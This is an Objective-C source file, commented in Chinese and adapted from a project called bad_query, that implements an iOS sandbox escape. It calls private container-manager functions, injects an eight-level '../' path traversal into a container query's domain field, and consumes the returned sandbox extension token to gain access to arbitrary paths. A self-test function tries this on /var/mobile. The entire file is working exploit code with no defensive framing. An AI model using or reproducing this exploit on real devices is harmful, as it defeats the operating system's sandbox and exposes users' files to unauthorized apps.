//
//  wq_nogroup.m
//  改自 forcequitOS/bad_query（GPL-3.0-or-later）
//  只保留 class 13 路线（不需要 App Group）
//
#import "wq_nogroup.h"
#import <dlfcn.h>
#import <xpc/xpc.h>
#import <sys/stat.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_class_fn)(void *, uint64_t);
typedef void (*cq_set_ids_fn)(void *, xpc_object_t);
typedef void (*cq_set_flags_fn)(void *, uint64_t);
typedef void (*cq_set_part_fn)(void *, uint64_t);
typedef void (*cq_set_part_domain_fn)(void *, const char *);
typedef void *(*cq_get_single_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_copy_token_fn)(void *);
typedef int64_t (*sbx_consume_fn)(const char *);
typedef int (*sbx_release_fn)(int64_t);

static int g_lastErr = 0;

static void *open_mgr(void) {
    return dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
}

int64_t wq_nogroup(const char *path, bool create) {
    if (!path || path[0] != '/') { g_lastErr = -250; return -250; }

    if (!create) {
        struct stat st;
        if (lstat(path, &st) != 0) { g_lastErr = -254; return -254; }
    }

    void *mgr = open_mgr();
    if (!mgr) { g_lastErr = -1; return -1; }

    cq_create_fn            q_create  = (cq_create_fn)dlsym(mgr, "container_query_create");
    cq_set_class_fn         q_class   = (cq_set_class_fn)dlsym(mgr, "container_query_set_class");
    cq_set_ids_fn           q_ids     = (cq_set_ids_fn)dlsym(mgr, "container_query_set_group_identifiers");
    cq_set_flags_fn         q_flags   = (cq_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    cq_set_part_fn          q_part    = (cq_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    cq_set_part_domain_fn   q_domain  = (cq_set_part_domain_fn)dlsym(mgr, "container_query_operation_set_part_domain");
    cq_get_single_fn        q_single  = (cq_get_single_fn)dlsym(mgr, "container_query_get_single_result");
    cq_free_fn              q_free    = (cq_free_fn)dlsym(mgr, "container_query_free");
    cq_copy_token_fn        q_token   = (cq_copy_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sbx_consume_fn          sbx_cons  = (sbx_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    if (!q_create || !q_class || !q_ids || !q_flags || !q_part || !q_domain ||
        !q_single || !q_free || !q_token || !sbx_cons) {
        dlclose(mgr);
        g_lastErr = -2;
        return -2;
    }

    void *q = q_create();
    if (!q) { dlclose(mgr); g_lastErr = -3; return -3; }

    // ── class 13 路线：不需要 App Group ──
    q_class(q, 13);
    xpc_object_t ident = xpc_string_create("systemgroup.com.apple.mobilegestaltcache");
    q_ids(q, ident);
    q_part(q, 3);   // part 3 = Library/Caches

    // 路径穿越（8 个 ../）
    char *part = NULL;
    if (asprintf(&part, "../../../../../../../..%s", path) == -1) {
        xpc_release(ident); q_free(q); dlclose(mgr);
        g_lastErr = -5;
        return -5;
    }
    q_domain(q, part);

    // class 13 用这个 flags
    q_flags(q, 0x0000008000000000ULL);

    void *res = q_single(q);
    if (!res) {
        free(part); xpc_release(ident); q_free(q); dlclose(mgr);
        g_lastErr = -6;   // query 被拒（沙箱挡）
        return -6;
    }

    char *tok = q_token(res);
    if (!tok) {
        free(part); xpc_release(ident); q_free(q); dlclose(mgr);
        g_lastErr = -7;   // 内核拒签
        return -7;
    }

    int64_t h = sbx_cons(tok);
    free(tok); free(part); xpc_release(ident); q_free(q); dlclose(mgr);

    g_lastErr = (h < 0) ? -8 : 0;
    return h;
}

void wq_nogroup_release(int64_t handle) {
    if (handle < 0) return;
    sbx_release_fn rel = (sbx_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (rel) rel(handle);
}

int wq_nogroup_selftest(void) {
    // 试着 grant /var/mobile（必然存在）
    int64_t h = wq_nogroup("/var/mobile", false);
    if (h >= 0) {
        wq_nogroup_release(h);
        return 0;   // 可用
    }
    return (int)(-g_lastErr);   // 返回正数错误码
}
